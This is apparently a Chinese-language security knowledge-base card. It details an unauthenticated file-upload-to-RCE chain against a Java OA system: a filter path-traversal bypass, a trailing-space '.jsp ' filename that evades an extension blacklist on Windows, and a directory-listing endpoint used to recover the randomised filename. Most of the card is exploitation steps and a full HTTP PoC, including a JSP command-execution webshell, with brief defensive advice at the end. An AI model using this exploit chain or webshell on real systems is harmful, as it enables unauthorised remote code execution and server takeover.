---
id: web-generic-file-upload-oa-visual-add-form-upload-directory-listing-getshell
title: OA visual_add.jsp 表单上传 getshell：全局过滤器只黑名单 jsp/jspx，Windows 尾空格落成 .jsp，mappingAddress 目录列举找回时间戳随机文件名
type: scenario
domain: web
path: web/generic/file-upload
technique: oa-visual-form-upload-space-suffix-mappingaddress-listing
tags:
- java
- jsp
- oa
- file-upload
- extension-blacklist
- trailing-space
- directory-listing
- random-filename
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V938
  verified_at: '2026-11-18T00:42:36+08:00'
  notes: 已对照 8725 原文与 13 图核对：web.xml DownLoadFilter、getRequestURI+indexOf 白名单（图01/02）、/oa/js/../netdisk/clouddisk.jsp 200 但页内权限非法（图03/04）、visual_add.jsp saveformvalue → FormDAOMgr.create（图05）、doUpload realPath+ServletInputStream（图07）、att1 filename=11111111111111.jsp 尾空格+image/jpeg 上传回显保存成功（图08）、日志落盘 D:\oa\oa\upfile\visual\archive_files\2021\2\1613977816837437484790.jsp（图09）、netdisk_public_mapping_list.jsp mappingAddress→File.listFiles 列举（图11/12）与列举页显示 16139778168441319228865.jsp（图13）均一致。修正：原文未展示上传请求行，PoC/步骤2 的 POST 已改为走同一过滤器绕过路径 /oa/js/../visual/visual_add.jsp（据图02 过滤器逻辑与原文未授权上传结论重构，未经复测）。未验证点：原文无命令执行回显截图，RCE 结论仅有文件落盘+列举证据；产品按代码包 com.redmoon.oa 标注为红帆 OA，版本未标注故未设 affected_versions。dedup 报告唯一 duplicate 为自身（exact 1.0），其余最高 oa-skey-filecase-netdisk-notice cosine 0.893，入口/绕过/找回方式不同，不同链，保留；跳过项 DownloadFilter 卡确已覆盖 /js/ 与 /test/../ 绕过。
url: /docs/web/generic/file-upload/web-generic-file-upload-oa-visual-add-form-upload-directory-listing-getshell/
draft: false
kb_aliases:
- visual_add.jsp 上传
- FormDAOMgr.create 上传
- OA 可视化表单附件上传
- netdisk_public_mapping_list.jsp 目录遍历
- mappingAddress 目录列举
- 时间戳随机文件名找回
---

## 一句话结论

某 Java OA（代码包 com.redmoon.oa）的 `visual_add.jsp` 表单保存流程会把 multipart 附件交给 `FormDAOMgr.create → doUpload` 落盘：上传代码本身不校验后缀，全局过滤器只把 `jsp/jspx` 列入黑名单，Windows 下用 `filename="xxx.jsp "`（尾随空格）即可让落盘文件实际成为 `.jsp`；文件按“年份/月份/时间戳+随机数”命名且响应不回显路径，但无需登录的 `netdisk_public_mapping_list.jsp?mappingAddress=<上传目录>` 会把目录内文件列举出来，据此拿到真实文件名后访问即获得 JSP 命令执行。

## 原理

- **上传入口无需登录**：`visual_add.jsp` 自身没有 `privilege.isUserLogin/isUserPrivValid` 检查；对 `/oa/visual/visual_add.jsp` 的访问由全局 DownloadFilter 控制，可配合其 indexOf 子串白名单路径穿越绕过（如 `/oa/js/../visual/visual_add.jsp`），见 [[web-generic-auth-oa-downloadfilter-protectfilter-path-substring-bypass]]。
- **上传逻辑不校验后缀**：页面按 `operation=saveformvalue` 调用 `com.redmoon.oa.visual.FormDAOMgr.create`，内部 `doUpload` 用 `ServletInputStream` 自行解析 multipart 并写入上传目录；`doUpload` 只拼接 `Global.getRealPath()`、日期目录与文件名，没有扩展名白名单。
- **全局过滤器只做 jsp/jspx 黑名单**：原文称上传点本身不做后缀检测，但全局过滤器禁止上传 `jsp`、`jspx`（未指明具体过滤器类）；该过滤为字符串黑名单，未做 trim/规范化；`filename="11111111111111.jsp "` 的后缀在比较时带上尾空格，绕过后端黑名单。
- **Windows 落盘语义**：Windows 文件系统 API 会去掉文件名末尾的空格，故 `xxx.jsp ` 最终写成 `xxx.jsp`，随后被容器按 JSP 解析（同类机制见 [[web-generic-file-upload-extension-blacklist-trailing-space]]）。
- **随机文件名与找回**：落盘文件名为时间戳+若干随机数（如 `1613977816837437484790.jsp`），先落 `FileUploadTmp` 再进入 `upfile/visual/archive_files/<年>/<月>/`，上传响应只提示“保存成功”，不返回路径，文件名存入数据库。
- **目录列举接口**：`netdisk_public_mapping_list.jsp` 位于 `/oa/public/`（该前缀在登录过滤器白名单内，无需登录），把请求参数 `mappingAddress` 直接 `new File(...)` 后 `File.listFiles()`，逐项输出文件名/大小/类型/修改时间——攻击者无需知道数据库内容即可枚举上传目录，拿到随机文件名。

## 触发条件

- 目标为使用该 OA 代码库的应用，存在 `visual_add.jsp`、`netdisk_public_mapping_list.jsp` 与 `upfile/visual/archive_files/` 上传目录。
- 运行在 Windows（尾随空格才会被文件系统去掉）；Linux 上需换用其它后缀绕过手法。
- 上传目录位于 Web 根下且允许 JSP 解析，应用进程对其有写权限。
- 未登录时能到达 `visual_add.jsp`（需利用过滤器路径穿越绕过，或已有任意会话）。

## 利用步骤

1. 用过滤器绕过访问可视化表单页：`GET /oa/js/../visual/visual_add.jsp`（直接访问会被 DownloadFilter 重定向到登录错误页）。
2. 以 `operation=saveformvalue` 提交 multipart（同样走过滤器绕过路径，POST 到 `/oa/js/../visual/visual_add.jsp`，否则会被 DownloadFilter 重定向）：附件字段名 `att1`（或按页面表单），`filename` 写成 `xxx.jsp `（末尾一个空格，空格后不要有其他字符），`Content-Type` 用 `image/jpeg` 等非黑名单值，内容为 JSP webshell。
3. 记下响应“保存成功”与当前年月；上传目录为 `upfile/visual/archive_files/<年>/<月>/`。
4. 目录列举找回文件名：`GET /oa/public/netdisk_public_mapping_list.jsp?mappingAddress=D:\oa\oa\upfile\visual\archive_files\<年>\<月>\`，在返回的“映射文件列表”中读取 `<时间戳><随机数>.jsp`。
5. 访问 `/oa/upfile/visual/archive_files/<年>/<月>/<文件名>.jsp?cmd=whoami` 执行命令。

## PoC

```http
GET /oa/js/../visual/visual_add.jsp HTTP/1.1
Host: target:8088
```

```http
POST /oa/js/../visual/visual_add.jsp HTTP/1.1
Host: target:8088
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryX

------WebKitFormBoundaryX
Content-Disposition: form-data; name="operation"

saveformvalue
------WebKitFormBoundaryX
Content-Disposition: form-data; name="att1"; filename="11111111111111.jsp "
Content-Type: image/jpeg

<%@ page import="java.util.*,java.io.*" %><% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
------WebKitFormBoundaryX
Content-Disposition: form-data; name="cwsHelper"

1
------WebKitFormBoundaryX--
```

```http
GET /oa/public/netdisk_public_mapping_list.jsp?mappingAddress=D:\oa\oa\upfile\visual\archive_files\2021\2\ HTTP/1.1
Host: target:8088
```

响应列表中出现 `1613977816837437484790.jsp` 后，访问 `/oa/upfile/visual/archive_files/2021/2/1613977816837437484790.jsp?cmd=whoami`。完整字段（`cws_textarea_year`、`cws_textarea_pages`、`att2` 等）需按目标页面表单补齐。

## 变体与关联

- **同一 OA 其它上传入口**：filecase/netdisk/notice 路由用原始文件名或 `getRandName`+后缀，配合可伪造 skey 打 JSP，见 [[web-generic-file-upload-oa-skey-filecase-netdisk-notice]]；本卡入口为 visual 表单保存，无需 skey，文件名恢复方式也不同（目录列举而非 SQL 注入）。
- **同一 mappingAddress 参数**：`getfile.jsp` 侧是任意文件读取（FileInputStream），见 [[web-generic-file-inclusion-oa-getfile-mappingaddress]]；本卡侧是目录列举（File.listFiles）。
- **随机文件名找回思路**：时间戳规律可配合 [[web-generic-file-upload-blind-timestamp-filename-bruteforce]]；有目录列举接口时优先列举，无需爆破。
- **过滤器绕过**：见 [[web-generic-auth-oa-downloadfilter-protectfilter-path-substring-bypass]]（其白名单 token 已包含 `/js/`、`/public`）。
- **边界**：上传目录禁止脚本解析、运行在 Linux（尾空格不会被去掉）、或 `netdisk_public_mapping_list.jsp` 被删除/加固时，该链断开。

## 检测与防御

- **上传**：文件名服务端生成且扩展名固定白名单（不保留用户后缀），比较前 `trim` 并去除尾部点/空格；上传目录移出 Web 根或禁止脚本执行。
- **目录列举**：`mappingAddress` 等路径参数白名单化并做 `getCanonicalPath()` 边界校验，禁止绝对路径与目录列举；`netdisk_public_mapping_list.jsp` 增加登录与权限校验。
- **过滤器**：对规范化后的路径做精确匹配，拒绝 `..`、`;` 与白名单子串出现在路径中段。
- **检测**：multipart `filename` 以空格结尾、`upfile/visual/archive_files/` 新增 JSP、`mappingAddress` 指向上传目录的列举请求、短时间后同目录 JSP 被执行访问。
